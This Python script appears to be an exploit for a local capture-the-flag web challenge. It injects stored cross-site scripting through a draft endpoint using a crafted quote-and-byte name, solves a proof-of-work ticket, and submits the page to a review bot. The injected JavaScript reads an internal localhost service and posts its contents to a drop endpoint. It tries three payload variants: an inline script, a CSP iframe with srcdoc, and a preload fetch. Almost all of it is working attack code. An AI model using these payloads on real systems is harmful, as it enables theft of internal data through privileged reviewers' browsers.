#!/usr/bin/env python3
from __future__ import annotations

import hashlib
import html
import json
import os
import re
import shlex
import struct
import subprocess
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
APP = f"http://127.0.0.1:{os.environ.get('APP_PORT', '28080')}"
REVIEW = f"http://127.0.0.1:{os.environ.get('REVIEW_PORT', '28081')}"
CONTAINER = "xdd-codex08-local"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def run(cmd: list[str], **kwargs) -> subprocess.CompletedProcess[str]:
    env = dict(os.environ)
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, **kwargs)


def ensure_stack() -> None:
    ps = run(["docker", "ps", "--filter", f"name=^{CONTAINER}$", "--format", "{{.Names}}"], timeout=10)
    if CONTAINER in ps.stdout.splitlines():
        return
    env = dict(os.environ)
    env["APP_PORT"] = os.environ.get("APP_PORT", "28080")
    env["REVIEW_PORT"] = os.environ.get("REVIEW_PORT", "28081")
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    p = subprocess.run(["bash", str(ROOT / "02_build_run_local_stack.sh")], cwd=ROOT, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, timeout=180)
    if p.returncode != 0:
        raise RuntimeError(f"stack failed\n{p.stdout[-4000:]}\n{p.stderr[-4000:]}")


def req(url: str, data: bytes | None = None, headers: dict[str, str] | None = None, timeout: int = 20):
    request = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=timeout) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(1_000_000)


def raw_name() -> bytes:
    return b"''''" + struct.pack("<H", 0x1800)


def create_raw_view(markup: str, label: str) -> str:
    body = b"&".join([
        b"name=" + urllib.parse.quote_from_bytes(raw_name()).encode(),
        b"memo=",
        b"slot=codex36-" + urllib.parse.quote(label).encode(),
    ])
    status, headers, resp = req(APP + "/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed {label}: {status} {loc!r} {resp[:200]!r}")
    return loc + "&" + urllib.parse.urlencode({"carry": markup})


def read_drop(slot: str) -> str:
    status, _headers, body = req(APP + "/drop.php?" + urllib.parse.urlencode({"slot": slot}))
    if status != 200:
        return f"HTTP {status}"
    text = body.decode("utf-8", "replace")
    m = re.search(r"<pre>(.*?)</pre>", text, re.S | re.I)
    return html.unescape(m.group(1)) if m else ""


def get_ticket() -> str:
    status, _headers, body = req(REVIEW + "/")
    if status != 200:
        raise RuntimeError(f"review GET failed {status}")
    m = re.search(r'name="ticket" value="([^"]+)"', body.decode("utf-8", "replace"))
    if not m:
        raise RuntimeError("ticket missing")
    return html.unescape(m.group(1))


def solve_stamp(ticket: str, zeros: int = 1) -> str:
    target = "0" * zeros
    stamp = 0
    while True:
        s = str(stamp)
        if hashlib.sha256(f"{ticket}:{s}".encode()).hexdigest().startswith(target):
            return s
        stamp += 1


def submit_review(internal_url: str) -> dict:
    ticket = get_ticket()
    stamp = solve_stamp(ticket, 1)
    body = urllib.parse.urlencode({"ticket": ticket, "stamp": stamp, "url": internal_url}).encode()
    status, _headers, resp = req(REVIEW + "/", body, {"Content-Type": "application/x-www-form-urlencoded"}, timeout=30)
    return {"status": status, "body": resp.decode("utf-8", "replace")[:400], "stamp": stamp}


def js(slot: str) -> str:
    return (
        "fetch('http://localhost:9100/archive/receipt')"
        ".then(r=>r.text())"
        f".then(t=>fetch('/drop.php?slot={urllib.parse.quote(slot)}',{{method:'POST',body:t}}))"
        f".catch(e=>fetch('/drop.php?slot={urllib.parse.quote(slot)}',{{method:'POST',body:'ERR:'+e}}))"
    )


def main() -> int:
    ensure_stack()
    policy = "default-src * 'unsafe-inline'; script-src * 'unsafe-inline'; connect-src *"
    cases = [
        ("localhost-direct-script", "codex36_localhost_direct", f"<script>{js('codex36_localhost_direct')}</script>"),
        ("localhost-srcdoc-child-csp", "codex36_localhost_srcdoc", '<iframe csp="' + html.escape(policy, quote=True) + '" srcdoc="' + html.escape("<script>" + js("codex36_localhost_srcdoc") + "</script>", quote=True) + '"></iframe>'),
        ("localhost-preload-fetch", "codex36_localhost_preload", '<link rel="preload" as="fetch" crossorigin href="http://localhost:9100/archive/receipt">'),
    ]
    results = []
    for label, slot, markup in cases:
        loc = create_raw_view(markup, label)
        internal = "http://localhost:8080" + loc
        before = read_drop(slot)
        review = submit_review(internal)
        subprocess.run(["sleep", "14"], check=False)
        after = read_drop(slot)
        results.append({"label": label, "slot": slot, "location": loc, "internal_url": internal, "before": before, "review": review, "after": after})
    report = {"app": APP, "review": REVIEW, "results": results, "hits": {r["label"]: r["after"] for r in results if r["after"]}}
    (ROOT / "36_localhost_reviewer_origin_probe.json").write_text(json.dumps(report, indent=2, sort_keys=True))
    lines = ["# localhost reviewer origin probe", f"app={APP}", f"review={REVIEW}"]
    for row in results:
        lines.append(f"{row['label']}: review_status={row['review']['status']} after={row['after']!r}")
    lines.append("hits=" + json.dumps(report["hits"], sort_keys=True))
    (ROOT / "36_localhost_reviewer_origin_probe.out").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
